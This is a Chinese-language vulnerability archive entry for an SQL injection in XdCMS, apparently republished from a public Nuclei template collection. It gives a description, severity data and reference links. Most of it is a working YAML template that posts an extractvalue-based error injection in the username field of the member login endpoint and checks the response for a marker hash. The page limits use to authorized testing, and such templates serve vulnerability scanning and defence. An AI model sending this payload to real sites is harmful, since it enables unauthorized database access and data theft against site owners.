---
title: 'xdcms-sqli: XdCMS - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: XdCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/xdcms-sqli.yaml
biupoc_url: https://poc.biu.life/ti/848HZ5IfYxBFhGatZHVEM6s7Q3sOq74ZLUrd2Kx4YVjslQjaQU3jeMy0P4Kepob0vU0CTaNcRBka
references:
- https://beaglesecurity.com/blog/vulnerability/xdcms-sql-injection.html
- https://s4e.io/tools/xdcms-sql-injection
- https://vulners.com/seebug/SSV:94952
- https://vulners.com/seebug/SSV:94951
- https://qkl.seebug.org/vuldb/ssvid-94948
- http://wooyun.2xss.cc/bug_detail.php?wybug_id=wooyun-2014-051735
- https://wooyun.laolisafe.com/bug_detail.php?wybug_id=wooyun-2014-051739
- https://github.com/ping-0day/templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.1.6
---

# xdcms-sqli: XdCMS - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/848HZ5IfYxBFhGatZHVEM6s7Q3sOq74ZLUrd2Kx4YVjslQjaQU3jeMy0P4Kepob0vU0CTaNcRBka) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：XdCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

XdCMS contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: xdcms-sqli

info:
  name: XdCMS - SQL Injection
  author: pikpikcu
  severity: critical
  description: XdCMS contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://www.uedbox.com/post/35188/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    max-request: 1
  tags: sqli,xdcms,vuln
variables:
  num: "999999999"

http:
  - method: POST
    path:
      - "{{BaseURL}}/index.php?m=member&f=login_save"

    headers:
      Content-Type: application/x-www-form-urlencoded

    body: |
      username=dd' or extractvalue(0x0a,concat(0x0a,md5({{num}})))#&password=dd&submit=+%B5%C7+%C2%BC+

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Content-Type: text/html"
        part: header

      - type: word
        words:
          - '{{md5({{num}})}}'
        part: body

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100fa69fcdd4a1e3a557640e407cb7218f1e58a4d57db7be0f18931165a7d93623f022100f9b38f67708b1762bd210fb1a5256a9065e7dcb5ed87962812587fb6a12e8703:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_xdcms-sqli-xdcms-sql-injection.yaml`](../../pocs/2025/2025_xdcms-sqli-xdcms-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/xdcms-sqli.yaml
- https://beaglesecurity.com/blog/vulnerability/xdcms-sql-injection.html
- https://s4e.io/tools/xdcms-sql-injection
- https://vulners.com/seebug/SSV:94952
- https://vulners.com/seebug/SSV:94951
- https://qkl.seebug.org/vuldb/ssvid-94948
- http://wooyun.2xss.cc/bug_detail.php?wybug_id=wooyun-2014-051735
- https://wooyun.laolisafe.com/bug_detail.php?wybug_id=wooyun-2014-051739
- https://github.com/ping-0day/templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.1.6
